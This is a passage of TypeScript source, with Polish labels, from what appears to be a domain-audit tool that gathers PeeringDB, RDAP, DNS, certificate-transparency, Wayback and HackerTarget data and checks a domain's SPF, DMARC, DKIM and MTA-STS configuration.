    { k: "Typ", v: net.info_type || (net.info_types || []).join(", ") || "—" },
    { k: "Ruch", v: net.info_traffic || "—" },
    { k: "Ratio", v: net.info_ratio || "—" },
    { k: "Zasięg", v: net.info_scope || "—" },
    { k: "IPv6", v: String(!!net.info_ipv6) },
    { k: "IRR AS-SET", v: net.irr_as_set || "—" },
    { k: "Prefiksy v4 / v6", v: `${net.info_prefixes4 ?? "—"} / ${net.info_prefixes6 ?? "—"}` },
    { k: "IX / facility", v: `${net.ix_count ?? "—"} / ${net.fac_count ?? "—"}` },
    { k: "Polityka", v: net.policy_general || "—" },
    { k: "WWW", v: net.website || "—" },
    { k: "Looking glass", v: net.looking_glass || "—" },
    { k: "Route server", v: net.route_server || "—" },
  ]});
  const [ix, fac] = await Promise.all([
    getJson(`https://www.peeringdb.com/api/netixlan?net_id=${encodeURIComponent(String(net.id))}`),
    getJson(`https://www.peeringdb.com/api/netfac?net_id=${encodeURIComponent(String(net.id))}`),
  ]);
  const ixs: any[] = Array.isArray(ix?.data) ? ix.data.slice() : [];
  const facs: any[] = Array.isArray(fac?.data) ? fac.data.slice() : [];
  if (ixs.length || facs.length) {
    const topIx = ixs.sort((a: any, b: any) => (b.speed || 0) - (a.speed || 0)).slice(0, 12)
      .map((i: any) => `${i.name}${i.speed ? ` (${Math.round(i.speed / 1000)} G)` : ""}${i.ipaddr4 ? `, ${i.ipaddr4}` : ""}`);
    const topFac = facs.slice(0, 12).map((f: any) => `${f.name}${f.city ? ` — ${f.city}` : ""}${f.country ? `, ${f.country}` : ""}`);
    out.push({ title: "🛰️ PeeringDB — IX / facility", rows: [
      { k: "IX (top)", v: topIx.join(" · ") || "—" },
      { k: "Facility (top)", v: topFac.join(" · ") || "—" },
    ]});
  }
}
async function addDomainIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  facts.baseDomain = baseDomainOf(hostname);
  const rdap = await getJson(`https://rdap.org/domain/${encodeURIComponent(hostname)}`);
  if (rdap) {
    const events = new Map<string, string>();
    for (const ev of rdap.events || []) if (ev.eventAction) events.set(String(ev.eventAction).toLowerCase(), String(ev.eventDate || ""));
    const registrar = findRegistrar(rdap.entities);
    const nameservers = (rdap.nameservers || []).map((n: any) => n.ldhName).filter(Boolean);
    facts.domainRegistrar = registrar;
    facts.domainCreated = events.get("registration");
    facts.domainExpires = events.get("expiration");
    facts.nameservers = nameservers;
    facts.domainAgeDays = daysSince(facts.domainCreated);
    facts.domainExpiryDays = daysUntil(facts.domainExpires);
    facts.dnsProvider = detectDnsProvider(nameservers);
    out.push({ title: "🌐 RDAP — domena", rows: [
      { k: "Domena", v: rdap.ldhName || hostname },
      { k: "Handle", v: rdap.handle || "—" },
      { k: "Rejestrator", v: registrar || "—" },
      { k: "Utworzona", v: events.get("registration") || "—" },
      { k: "Wiek", v: facts.domainAgeDays !== undefined ? `${facts.domainAgeDays} dni` : "—" },
      { k: "Wygasa", v: events.get("expiration") || "—" },
      { k: "Ostatnia zmiana", v: events.get("last changed") || "—" },
      { k: "Status", v: (rdap.status || []).join(", ") || "—" },
      { k: "Nameservery", v: nameservers.join(", ") || "—" },
      { k: "DNS provider", v: facts.dnsProvider || "—" },
      { k: "DNSSEC", v: rdap.secureDNS ? String(!!rdap.secureDNS.delegationSigned) : "—" },
    ]});
  }
  const types = ["A", "AAAA", "CNAME", "MX", "TXT", "NS", "CAA", "SOA", "DS", "DNSKEY"];
  const answers = await Promise.all(types.map(t => doh(hostname, t)));
  const dnsRows: Row[] = [];
  const noData: string[] = [];
  const unavailable: string[] = [];
  const typeCodes: Record<string, number> = { A: 1, AAAA: 28, CNAME: 5, MX: 15, TXT: 16, NS: 2, CAA: 257, SOA: 6, DS: 43, DNSKEY: 48 };
  const statusNames: Record<number, string> = { 0: "NOERROR", 1: "FORMERR", 2: "SERVFAIL", 3: "NXDOMAIN", 4: "NOTIMP", 5: "REFUSED" };
  const ttl = (a: any) => {
    const seconds = Number(a.TTL);
    if (!Number.isFinite(seconds)) return "";
    const human = seconds >= 86400 ? `${(seconds / 86400).toFixed(seconds % 86400 ? 1 : 0)} d` : seconds >= 3600 ? `${(seconds / 3600).toFixed(seconds % 3600 ? 1 : 0)} h` : seconds >= 60 ? `${(seconds / 60).toFixed(seconds % 60 ? 1 : 0)} min` : `${seconds} s`;
    return ` · cache ${human} (${seconds} s)`;
  };
  const dnssecInfo = answers.find(r => r)?.AD === true ? "AD: resolver potwierdził podpis DNSSEC" : "AD: resolver nie potwierdził podpisu DNSSEC";
  const meta = answers.find(r => r);
  const rcode = meta ? (statusNames[Number(meta.Status)] || `DNS status ${meta.Status}`) : "brak odpowiedzi";
  const resolvers = uniq(answers.map(r => r?._resolver).filter(Boolean));
  const dnsTargets: string[] = [];
  for (let i = 0; i < types.length; i++) {
    const type = types[i];
    const response = answers[i];
    const records = (response?.Answer || []).filter((a: any) => Number(a.type) === typeCodes[type] && Boolean(a.data));
    const vals = records.map((a: any) => {
      const data = String(a.data).trim();
      let detail = data;
      if (type === "MX") {
        const m = /^(\d+)\s+(.+)$/.exec(data);
        if (m) {
          const target = m[2].replace(/\.$/, "");
          detail = `priorytet ${m[1]} · host ${target}`;
          dnsTargets.push(target);
        }
      } else if (type === "NS" || type === "CNAME") {
        detail = data.replace(/\.$/, "");
        dnsTargets.push(detail);
      }
      else if (type === "CAA") {
        const m = /^(\d+)\s+(\S+)\s+"?([^\"]+)"?$/.exec(data);
        if (m) detail = `${m[2]} · ${m[3]} · flaga ${m[1]}${Number(m[1]) & 128 ? " · bit krytyczny" : ""}`;
      } else if (type === "SOA") {
        const p = data.split(/\s+/);
        if (p.length >= 7) detail = `primary ${p[0].replace(/\.$/, "")} · kontakt ${p[1].replace(/\.$/, "")} · serial ${p[2]} · refresh ${p[3]} s · retry ${p[4]} s · expire ${p[5]} s · minimum ${p[6]} s`;
      } else if (type === "DS") {
        const p = data.split(/\s+/);
        if (p.length >= 4) detail = `key tag ${p[0]} · alg ${p[1]} · digest typ ${p[2]} · ${p[3]}`;
      } else if (type === "DNSKEY") {
        const p = data.split(/\s+/);
        if (p.length >= 4) {
          const alg: Record<string, string> = { "8": "RSA/SHA-256", "10": "RSA/SHA-512", "13": "ECDSA P-256/SHA-256", "14": "ECDSA P-384/SHA-384", "15": "Ed25519", "16": "Ed448" };
          const role = Number(p[0]) & 1 ? "KSK / Zone Key" : "ZSK / Zone Key";
          detail = `${role} · ${alg[p[2]] || `algorytm ${p[2]}`} · klucz publiczny ${p[3].length} znaków base64`;
        }
      } else if (type === "TXT") detail = decodeTxtData(data);
      const owner = String(a.name || "").replace(/\.$/, "");
      const ownerInfo = owner && owner.toLowerCase() !== hostname.toLowerCase() ? ` · właściciel: ${owner}` : "";
      return { detail: `${detail}${ownerInfo}${ttl(a)}` };
    });
    if (type === "CAA") {
      facts.caaChecked = Boolean(response && (vals.length || response.Status === 0));
      if (vals.length) facts.caaRecords = vals.map((v: { detail: string }) => v.detail);
    }
    if (type === "SOA" && vals.length) facts.soaRecord = vals[0].detail;
    if (type === "MX" && vals.length) facts.mxRecords = vals.map((v: { detail: string }) => v.detail);
    if ((type === "DS" || type === "DNSKEY") && vals.length) (facts.dnssecRecords ||= []).push(...vals.map((v: { detail: string }) => `${type}: ${v.detail}`));
    if (vals.length) vals.forEach((value: { detail: string }, index: number) => dnsRows.push({
      k: `${type}${vals.length > 1 ? ` · ${index + 1}/${vals.length}` : ""}`,
      v: value.detail,
    }));
    else if (!response) unavailable.push(type);
    else if (response.Status === 0) noData.push(type);
    else dnsRows.push({ k: type, v: `${statusNames[Number(response.Status)] || `DNS status ${response.Status}`}${response.Comment ? ` · ${String(response.Comment).slice(0, 180)}` : ""}` });
    if (type === "NS" && records.length && !facts.nameservers?.length) {
      const ns = records.map((a: any) => String(a.data || "").replace(/\.$/, "")).filter(Boolean);
      facts.nameservers = ns;
      facts.dnsProvider = detectDnsProvider(ns);
    }
    if (type === "CNAME" && records.length) facts.mainCname = records.map((a: any) => String(a.data || "").replace(/\.$/, "")).filter(Boolean).join(", ");
  }
  if (noData.length) dnsRows.push({ k: "Brak rekordu", v: `${noData.join(", ")} · odpowiedź NOERROR (brak danych tego typu)` });
  if (unavailable.length) dnsRows.push({ k: "Brak odpowiedzi", v: `${unavailable.join(", ")} · resolver nie zwrócił odpowiedzi` });
  const resolverFlags: string[] = [];
  if (meta?.RA) resolverFlags.push("resolver obsługuje rekurencję");
  if (meta?.AD) resolverFlags.push("odpowiedź DNSSEC zweryfikowana (AD)");
  if (dnsRows.length) {
    dnsRows.unshift({ k: "Odpowiedź resolvera", v: `${rcode} · ${resolvers.join(" + ") || "brak resolvera"}${resolverFlags.length ? ` · ${resolverFlags.join(" · ")}` : ` · ${dnssecInfo}`}` });
    dnsRows.unshift({ k: "Badana nazwa", v: hostname });
    out.push({ title: "🌐 DNS — rekordy domeny", rows: dnsRows });
  }
  const mailAndNsHosts = uniq(dnsTargets.map(h => h.replace(/\.$/, "").toLowerCase())).filter(h => h && h !== hostname).slice(0, 10);
  if (mailAndNsHosts.length) {
    const resolved = await mapLimit(mailAndNsHosts, 5, async host => {
      const [a, aaaa] = await Promise.all([doh(host, "A"), doh(host, "AAAA")]);
      const ips = uniq([...(a?.Answer || []).filter((r: any) => Number(r.type) === 1).map((r: any) => String(r.data)), ...(aaaa?.Answer || []).filter((r: any) => Number(r.type) === 28).map((r: any) => String(r.data))]);
      return { host, ips };
    });
    const hostRows = resolved.filter(r => r.ips.length).map(r => ({ k: r.host, v: r.ips.join(" · ") }));
    if (hostRows.length) out.push({ title: "🧭 DNS — adresy hostów MX / NS / CNAME", rows: hostRows });
  }
  const ct = await getJson(`https://crt.sh/?q=${encodeURIComponent("%." + hostname)}&output=json`);
  if (Array.isArray(ct)) {
    const subs = uniq(ct.flatMap((x: any) => String(x.name_value || "").split(/\r?\n/)).map((s: string) => s.trim().toLowerCase()).filter(Boolean)).sort();
    facts.subdomainCount = Math.max(facts.subdomainCount || 0, subs.length);
    if (subs.length) {
      facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, subs);
      const shown = subs.slice(0, 60);
      out.push({ title: "🌐 crt.sh — subdomeny (CT)", rows: [
        { k: "Znalezione", v: String(subs.length) },
        { k: "Lista", v: shown.join(", ") + (subs.length > shown.length ? ` … (+${subs.length - shown.length})` : "") },
      ]});
    }
  }
  const ht = await getText(`https://api.hackertarget.com/hostsearch/?q=${encodeURIComponent(hostname)}`);
  if (ht) {
    const lines = ht.trim().split(/\r?\n/).map((s: string) => s.trim()).filter(Boolean);
    if (lines.length && !/error|api count exceeded/i.test(lines[0])) {
      const pairs = lines.map(line => {
        const [host, ip] = line.split(",").map(s => s.trim());
        return { host: (host || "").toLowerCase(), ip };
      }).filter(p => p.host);
      const hostNames = uniq(pairs.map(p => p.host));
      facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, hostNames);
      facts.subdomainCount = Math.max(facts.subdomainCount || 0, hostNames.length);
      const shown = pairs.slice(0, 60).map(p => `${p.host}${p.ip ? ` (${p.ip})` : ""}`);
      out.push({ title: "🌐 HackerTarget — subdomeny", rows: [
        { k: "Hosty", v: String(hostNames.length) },
        { k: "Lista", v: shown.join("\n") + (pairs.length > shown.length ? `\n… (+${pairs.length - shown.length})` : "") },
      ]});
    }
  }
}
async function addWaybackIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const url = `https://web.archive.org/cdx/search/cdx?url=${encodeURIComponent(hostname)}/*&output=json&limit=60&collapse=urlkey&fl=original,timestamp`;
  const d = await getJson(url);
  if (!Array.isArray(d) || d.length < 2) return;
  const rows = d.slice(1);
  const urls = uniq(rows.map((r: any[]) => String(r[0] || "")).filter(Boolean));
  const stamps = rows.map((r: any[]) => String(r[1] || "")).filter(Boolean).sort();
  if (!urls.length) return;
  const fmt = (s?: string) => s && s.length >= 8 ? `${s.slice(0, 4)}-${s.slice(4, 6)}-${s.slice(6, 8)}` : "—";
  out.push({ title: "📚 Wayback Machine — historia URL", rows: [
    { k: "URL-e w archiwum", v: String(urls.length) },
    { k: "Najstarszy", v: fmt(stamps[0]) },
    { k: "Najnowszy", v: fmt(stamps[stamps.length - 1]) },
    { k: "Próbka URL", v: urls.slice(0, 25).join(" · ") },
  ]});
  facts.waybackUrls = urls.slice(0, 20);
}
type SpfTree = { domains: string[]; records: Record<string, string>; lookupTerms: number; unresolved: string[]; multiple: string[]; missing: string[]; unavailable: string[]; cycles: string[]; capped: boolean };
function rsaDkimModulusBits(base64: string): number | undefined {
  try {
    const bytes = Uint8Array.from(atob(base64.replace(/\s+/g, "")), c => c.charCodeAt(0));
    let offset = 0;
    const readLength = (): number => {
      const first = bytes[offset++];
      if (first === undefined) throw new Error("DER length missing");
      if ((first & 0x80) === 0) return first;
      const count = first & 0x7f;
      if (!count || count > 4 || offset + count > bytes.length) throw new Error("DER length invalid");
      let length = 0;
      for (let i = 0; i < count; i++) length = length * 256 + bytes[offset++];
      return length;
    };
    if (bytes[offset++] !== 0x30) return undefined;
    const sequenceLength = readLength();
    if (sequenceLength > bytes.length - offset || bytes[offset++] !== 0x02) return undefined;
    const modulusLength = readLength();
    if (!modulusLength || modulusLength > bytes.length - offset) return undefined;
    const integerEnd = offset + modulusLength;
    while (offset < integerEnd - 1 && bytes[offset] === 0) offset++;
    const firstByte = bytes[offset];
    const remainingBytes = integerEnd - offset;
    if (firstByte === undefined || remainingBytes <= 0) return undefined;
    return (remainingBytes - 1) * 8 + Math.floor(Math.log2(firstByte)) + 1;
  } catch { return undefined; }
}
async function inspectSpfTree(domain: string, rootRecords?: string[], rootAvailable = true): Promise<SpfTree> {
  const result: SpfTree = { domains: [], records: {}, lookupTerms: 0, unresolved: [], multiple: [], missing: [], unavailable: [], cycles: [], capped: false };
  const cache = new Map<string, Promise<{ records: string[]; available: boolean }>>();
  const readRecords = (host: string) => {
    const key = host.toLowerCase();
    if (!cache.has(key)) cache.set(key, doh(host, "TXT").then(r => ({ records: txtValues(r).filter(v => /^v=spf1(?:\s|$)/i.test(v)), available: Boolean(r && [0, 3].includes(Number(r.Status))) })));
    return cache.get(key)!;
  };
  if (rootRecords) cache.set(domain.toLowerCase(), Promise.resolve({ records: rootRecords, available: rootAvailable }));
  let visits = 0;
  const walk = async (host: string, path: string[], depth: number): Promise<number> => {
    const normalized = host.toLowerCase().replace(/\.$/, "");
    if (path.includes(normalized)) { result.cycles.push(`${path.join(" → ")} → ${normalized}`); return 0; }
    if (depth > 8 || visits >= 25) { result.capped = true; return 0; }
    visits++;
    result.domains.push(normalized);
    const lookup = await readRecords(normalized);
    if (!lookup.available) { result.unavailable.push(normalized); return 0; }
    if (!lookup.records.length && path.length) result.missing.push(normalized);
    if (lookup.records.length !== 1) {
      if (lookup.records.length > 1) result.multiple.push(`${normalized}: ${lookup.records.length} rekordy SPF`);
      return 0;
    }
    result.records[normalized] = lookup.records[0];
    const terms = lookup.records[0].trim().split(/\s+/).slice(1);
    let count = 0;
    const references: string[] = [];
    const nextPath = [...path, normalized];
    for (const raw of terms) {
      const term = raw.replace(/^[+\-~?]/, "");
      if (/^(?:a(?=$|[:/])|mx(?=$|[:/])|ptr(?=$|:)|exists:|include:)/i.test(term) || /^redirect=/i.test(term)) count++;
      const reference = /^(?:include:|redirect=)(.+)$/i.exec(term)?.[1];
      if (!reference) continue;
      if (/%\{/.test(reference)) { result.unresolved.push(`${normalized}: ${reference} (makro SPF)`); continue; }
      if (!/^(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)*[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.?$/i.test(reference)) {
        result.unresolved.push(`${normalized}: ${reference} (niepoprawna nazwa)`);
        continue;
      }
      references.push(reference);
    }
    const nestedCounts = await Promise.all(references.map(reference => walk(reference, nextPath, depth + 1)));
    return count + nestedCounts.reduce((sum, childCount) => sum + childCount, 0);
  };
  result.lookupTerms = await walk(domain, [], 0);
  result.domains = uniq(result.domains);
  result.unresolved = uniq(result.unresolved);
  result.multiple = uniq(result.multiple);
  result.missing = uniq(result.missing);
  result.unavailable = uniq(result.unavailable);
  result.cycles = uniq(result.cycles);
  return result;
}
async function addEmailSecurityIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  // DKIM selectors are not enumerable; this is a broad, explicitly limited
  // dictionary probe. A miss does not prove that the domain has no DKIM.
  const dkimSelectors = ["default", "google", "selector1", "selector2", "selector3", "selector2023", "selector2024", "selector2025", "selector2026", "k1", "k2", "k3", "mail", "email", "dkim", "dkim1", "dkim2", "s1", "s2", "s3", "smtp", "sendgrid", "amazonses", "mandrill", "cm", "zoho", "protonmail", "m1", "m2", "mx", "key1", "key2", "hs1", "hs2", "hubspot", "zendesk1", "zendesk2", "mailjet", "postmark", "sparkpost", "em", "d", "google1", "google2", "everlytickey1", "everlytickey2"];
  let [txt, dmarcResp, bimiResp, mtaStsResp, tlsRptResp, dnskeyResp, dsResp, mailMxResp, dkimResults] = await Promise.all([
    doh(hostname, "TXT"),
    doh(`_dmarc.${hostname}`, "TXT"),
    doh(`default._bimi.${hostname}`, "TXT"),
    doh(`_mta-sts.${hostname}`, "TXT"),
    doh(`_smtp._tls.${hostname}`, "TXT"),
    doh(hostname, "DNSKEY"),
    doh(hostname, "DS"),
    doh(hostname, "MX"),
    mapLimit(dkimSelectors, 12, async sel => ({ sel, response: await doh(`${sel}._domainkey.${hostname}`, "TXT") })),
  ]);
  const dnsReadable = (response: any) => Boolean(response && [0, 3].includes(Number(response.Status)));
  const spfRecords = txtValues(txt).filter(v => /^v=spf1(?:\s|$)/i.test(v));
  const spf = spfRecords[0];
  let dmarcInherited = false;
  const orgBaseForDmarc = baseDomainOf(hostname);
  if (orgBaseForDmarc !== hostname.toLowerCase().replace(/\.$/, "") && !txtValues(dmarcResp).some(v => /^v=DMARC1(?:;|$)/i.test(v))) {
    const orgDmarcResp = await doh(`_dmarc.${orgBaseForDmarc}`, "TXT").catch(() => null);
    if (orgDmarcResp && txtValues(orgDmarcResp).some(v => /^v=DMARC1(?:;|$)/i.test(v))) { dmarcResp = orgDmarcResp; dmarcInherited = true; }
  }
  const dmarcCandidates = txtValues(dmarcResp).filter(v => /^v=DMARC1(?:;|$)/i.test(v));
  const dmarc = dmarcCandidates.find(v => /^v=DMARC1(?:;|$)/.test(v));
  const bimi = txtValues(bimiResp).find(v => /^v=BIMI1/i.test(v));
  const mtaSts = txtValues(mtaStsResp).find(v => /^v=STSv1(?:;|$)/.test(v));
  const tlsRptCandidates = txtValues(tlsRptResp).filter(v => /^v=TLSRPTv1(?:;|$)/.test(v));
  const tlsRpt = tlsRptCandidates[0];
  const dnskeys = (dnskeyResp?.Answer || []).filter((a: any) => Number(a.type) === 48);
  const dsRecords = (dsResp?.Answer || []).filter((a: any) => Number(a.type) === 43);
  const mxRecords = (mailMxResp?.Answer || []).filter((a: any) => Number(a.type) === 15).map((a: any) => {
    const m = /^(\d+)\s+(.+)$/.exec(String(a.data || ""));
    return m ? { priority: Number(m[1]), host: m[2].replace(/\.$/, ""), ttl: a.TTL } : undefined;
  }).filter(Boolean) as Array<{ priority: number; host: string; ttl?: number }>;
  let implicitMxAddresses: string[] = [];
  if (!mxRecords.length && mailMxResp?.Status === 0) {
    const [a, aaaa] = await Promise.all([doh(hostname, "A"), doh(hostname, "AAAA")]);
    implicitMxAddresses = uniq([...(a?.Answer || []).filter((r: any) => Number(r.type) === 1).map((r: any) => String(r.data)), ...(aaaa?.Answer || []).filter((r: any) => Number(r.type) === 28).map((r: any) => String(r.data))]);
  }
  const mxHosts = uniq(mxRecords.length ? mxRecords.map(r => r.host) : implicitMxAddresses.length ? [hostname] : []);
  const [mxTlsaResults, mxAddressResults] = await Promise.all([
    mapLimit(mxHosts, 5, async host => ({ host, response: await doh(`_25._tcp.${host}`, "TLSA") })),
    mapLimit(mxHosts, 5, async host => {
      const [a, aaaa] = await Promise.all([doh(host, "A"), doh(host, "AAAA")]);
      return { host, ips: uniq([...(a?.Answer || []).filter((r: any) => Number(r.type) === 1).map((r: any) => String(r.data)), ...(aaaa?.Answer || []).filter((r: any) => Number(r.type) === 28).map((r: any) => String(r.data))]) };
    }),
  ]);
  const mailTlsaRecords = mxTlsaResults.flatMap(r => (r.response?.Answer || []).filter((a: any) => Number(a.type) === 52).map((a: any) => ({ host: r.host, data: String(a.data || ""), ttl: a.TTL, dnssec: Boolean(r.response?.AD) })));
  const spfMechanisms = spf ? spf.split(/\s+/).slice(1) : [];
  const spfTree = await inspectSpfTree(hostname, spfRecords, Boolean(txt && [0, 3].includes(Number(txt.Status))));
  const spfAll = spfMechanisms.find(m => /^[+\-~?]?all$/i.test(m));
  const spfQualifier = spfAll?.[0] && /[+\-~?]/.test(spfAll[0]) ? spfAll[0] : "+";
  const spfPolicy = spf ? (spfAll ? ({ "+": "PASS — jawne dozwolenie", "-": "FAIL — odrzucaj", "~": "SOFTFAIL — oznacz jako podejrzane", "?": "NEUTRAL — bez rozstrzygnięcia" }[spfQualifier]) : "brak mechanizmu all — pozostałe źródła dostają wynik neutralny") : dnsReadable(txt) ? "brak" : "brak (DNS niedostępny — potwierdź dig)";
  const dmarcTags = new Map<string, string>();
  const dmarcTagNames: string[] = [];
  if (dmarc) for (const part of dmarc.split(";")) {
    const i = part.indexOf("=");
    if (i > 0) {
      const key = part.slice(0, i).trim();
      dmarcTagNames.push(key);
      dmarcTags.set(key, part.slice(i + 1).trim());
    }
  }
  const duplicateDmarcTags = uniq(dmarcTagNames.filter((key, index) => dmarcTagNames.indexOf(key) !== index));
  const unknownDmarcTags = uniq(dmarcTagNames.filter(key => !["v", "adkim", "aspf", "fo", "np", "p", "psd", "rua", "ruf", "sp", "t"].includes(key)));
  const dmarcPolicy = dmarc ? (dmarcTags.get("p") || "none (domyślnie)") : dnsReadable(dmarcResp) ? "brak" : "brak (DNS niedostępny — potwierdź dig)";
  const invalidDmarcValues = [
    ...(dmarcTags.has("p") && !["none", "quarantine", "reject"].includes(dmarcTags.get("p") || "") ? ["p"] : []),
    ...(["sp", "np"].some(k => dmarcTags.has(k) && !["none", "quarantine", "reject"].includes(dmarcTags.get(k) || "")) ? ["sp/np"] : []),
    ...(dmarcTags.has("t") && !["y", "n"].includes(dmarcTags.get("t") || "") ? ["t"] : []),
    ...(["adkim", "aspf"].some(k => dmarcTags.has(k) && !["r", "s"].includes(dmarcTags.get(k) || "")) ? ["adkim/aspf"] : []),
  ];
  const dmarcUsable = Boolean(dmarc && dmarcCandidates.length === 1 && !duplicateDmarcTags.length && !invalidDmarcValues.length);
  const foundDkim: Array<{ selector: string; value: string; keyType: string; keyBits?: number; ttl?: number; revoked: boolean }> = [];
  const invalidDkim: string[] = [];
  const dkimAnswered = dkimResults.filter(r => dnsReadable(r?.response)).length;
  for (const r of dkimResults) {
    if (!r) continue;
    const recs = txtValues(r.response).filter(v => /(?:^|;)\s*p=/i.test(v));
    for (const value of recs) {
      const keyTags = value.split(";").map(part => part.trim()).filter(Boolean).map(part => {
        const i = part.indexOf("=");
        return (i > 0 ? [part.slice(0, i).trim(), part.slice(i + 1).trim()] : [part.trim(), ""]) as [string, string];
      });
      const duplicateKeyTags = uniq(keyTags.map(([tag]) => tag).filter((tag, index, all) => all.indexOf(tag) !== index));
      if (duplicateKeyTags.length) { invalidDkim.push(`${r.sel}: powtórzone tagi ${duplicateKeyTags.join(", ")}`); continue; }
      const tags = new Map(keyTags);
      const versionTag = tags.get("v");
      const firstTag = value.split(";")[0]?.split("=")[0]?.trim();
      if (versionTag && (versionTag !== "DKIM1" || firstTag !== "v")) { invalidDkim.push(`${r.sel}: niepoprawny tag v`); continue; }
      const keyAlgorithm = tags.get("k") || "rsa";
      const keyType = tags.has("k") ? keyAlgorithm : "rsa (domyślny)";
      const key = tags.get("p") || "";
      if (!key && !tags.has("p")) { invalidDkim.push(`${r.sel}: brak wymaganego tagu p`); continue; }
      if (key && (!/^[A-Za-z0-9+/]+={0,2}$/.test(key) || key.length % 4 === 1)) { invalidDkim.push(`${r.sel}: p nie wygląda na poprawny Base64`); continue; }
      const keyBits = keyAlgorithm.toLowerCase() === "rsa" && key ? rsaDkimModulusBits(key) : undefined;
      const answer = r.response?.Answer?.find((a: any) => Number(a.type) === 16);
      foundDkim.push({ selector: r.sel, value, keyType, keyBits, ttl: answer?.TTL, revoked: !key });
    }
  }
  const dmarcTag = (key: string) => dmarcTags.get(key);
  const dmarcReporting = [dmarcTag("rua") ? `rua=${dmarcTag("rua")}` : "", dmarcTag("ruf") ? `ruf=${dmarcTag("ruf")}` : ""].filter(Boolean).join(" · ");
  const dmarcAlignment = `adkim=${dmarcTag("adkim") || "r (domyślnie)"} · aspf=${dmarcTag("aspf") || "r (domyślnie)"}`;
  const dnssecAd = Boolean(dnskeyResp?.AD || dsResp?.AD);
  const dnssecStatus = dnssecAd ? "zweryfikowane przez resolver (flaga AD)" : (dsRecords.length || dnskeys.length) ? "rekordy są, ale resolver nie potwierdził AD" : (!dnskeyResp || !dsResp) ? "brak odpowiedzi DNS" : "brak DS/DNSKEY — domena może nie być podpisana";
  const mtaPolicy = await getText(`https://mta-sts.${hostname}/.well-known/mta-sts.txt`);
  const mtaFields = mtaPolicy?.split(/\r?\n/).map(s => s.trim()).filter(Boolean) || [];
  const mtaMode = mtaFields.find(s => /^mode:/i.test(s))?.split(":").slice(1).join(":").trim();
  const mtaMx = mtaFields.filter(s => /^mx:/i.test(s)).map(s => s.slice(s.indexOf(":") + 1).trim());
  const mtaMaxAge = mtaFields.find(s => /^max_age:/i.test(s))?.split(":").slice(1).join(":").trim();
  const mtaVersion = mtaFields.find(s => /^version:/i.test(s))?.split(":").slice(1).join(":").trim();
  const mtaId = mtaSts?.split(";").map(s => s.trim()).find(s => /^id=/i.test(s))?.slice(3).trim();
  const mtaPolicyIssues: string[] = [];
  if (mtaSts && !/;\s*id=[^;\s]+/i.test(mtaSts)) mtaPolicyIssues.push("rekord DNS nie ma id");
  if (mtaPolicy) {
    if (mtaVersion !== "STSv1") mtaPolicyIssues.push("brak poprawnego version: STSv1");
    if (!/^(enforce|testing|none)$/.test(mtaMode || "")) mtaPolicyIssues.push("brak poprawnego mode");
    if (!mtaMaxAge || !/^\d+$/.test(mtaMaxAge) || Number(mtaMaxAge) > 31557600) mtaPolicyIssues.push("max_age poza zakresem lub brak");
    if (mtaMode !== "none" && !mtaMx.length) mtaPolicyIssues.push("brak wymaganego mx");
    if (mtaMx.some(pattern => pattern.includes("*") && !/^\*\.[a-z0-9.-]+$/i.test(pattern))) mtaPolicyIssues.push("niepoprawny wildcard w mx");
    if ((mxRecords.length || implicitMxAddresses.length) && mtaMx.length) {
      const matches = (host: string, pattern: string) => {
        const h = host.toLowerCase().replace(/\.$/, "");
        const p = pattern.toLowerCase().replace(/\.$/, "");
        if (!p.startsWith("*.")) return h === p;
        const suffix = p.slice(2);
        return h.endsWith(`.${suffix}`) && h.split(".").length === suffix.split(".").length + 1;
      };
      const actualMxHosts = mxRecords.length ? mxRecords.map(r => r.host) : implicitMxAddresses.length ? [hostname] : [];
      const missed = actualMxHosts.filter(host => !mtaMx.some(pattern => matches(host, pattern)));
      if (missed.length) mtaPolicyIssues.push(`MX poza polityką: ${missed.join(", ")}`);
    }
  }
  facts.spfChecked = dnsReadable(txt);
  facts.dmarcChecked = dnsReadable(dmarcResp);
  facts.spfPolicy = spfPolicy;
  facts.dmarcPolicy = dmarcPolicy;
  facts.dkimSelectors = foundDkim.filter(r => !r.revoked).map(r => `${r.selector} (${r.keyType}${r.keyBits ? ` ${r.keyBits} bit` : ""})`);
  const dkimFound = foundDkim.some(r => !r.revoked);
  const hasDmarcEnforcement = dmarcUsable && /^(reject|quarantine)$/i.test(dmarcPolicy) && dmarcTag("t") !== "y";
  facts.dmarcTestMode = !!dmarc && dmarcUsable && dmarcTag("t") === "y";
  facts.dmarcSp = dmarcTag("sp") || undefined;
  facts.dmarcInherited = dmarcInherited;
  facts.emailSecurity = (!dnsReadable(txt) || !dnsReadable(dmarcResp)) ? "Niepełne dane DNS" : (!dmarcUsable || !spf) ? "Wymaga poprawy" : (!hasDmarcEnforcement || !dkimFound || !mtaSts || !mtaPolicy || mtaPolicyIssues.length > 0 || !spfAll || spfQualifier === "+") ? "Częściowa ochrona" : "Podstawowe mechanizmy wykryte";
  if ((dnsReadable(dmarcResp) && !dmarc) || (dmarc && /^(none|brak)/i.test(dmarcPolicy))) addRisk(facts, dmarc ? "DMARC none" : "DMARC brak");
  if (dnsReadable(txt) && !spf) addRisk(facts, "SPF brak");
  if (spfAll && spfQualifier === "+") addRisk(facts, "SPF +all");
  const rows: Row[] = [
    { k: "Cel", v: hostname },
    { k: "SPF — werdykt", v: !spf ? (dnsReadable(txt) ? "Nie znaleziono rekordu SPF" : "Nie udało się wiarygodnie odczytać TXT") : `${spfPolicy} · mechanizm końcowy: ${spfAll || "brak"}` },
  ];
  if (spf) {
    rows.push({ k: "SPF — rekord", v: spf });
    const mechanismNames: Record<string, string> = { all: "all (domyślna decyzja dla pozostałych nadawców)", a: "a (adresy A/AAAA domeny)", mx: "mx (adresy serwerów MX)", include: "include (delegowana polityka SPF)", ip4: "ip4 (sieć IPv4)", ip6: "ip6 (sieć IPv6)", exists: "exists (dynamiczne sprawdzenie A)", ptr: "ptr (reverse DNS; mechanizm odradzany)", redirect: "redirect (przekazanie całej oceny SPF)" };
    const readableMechanisms = spfMechanisms.map(m => {
      const term = m.replace(/^[+\-~?]/, "");
      const kind = term.includes(":") ? term.slice(0, term.indexOf(":")) : term.includes("=") ? term.slice(0, term.indexOf("=")) : term.split(/[/:]/)[0];
      return `${m} — ${mechanismNames[kind.toLowerCase()] || "mechanizm SPF"}`;
    });
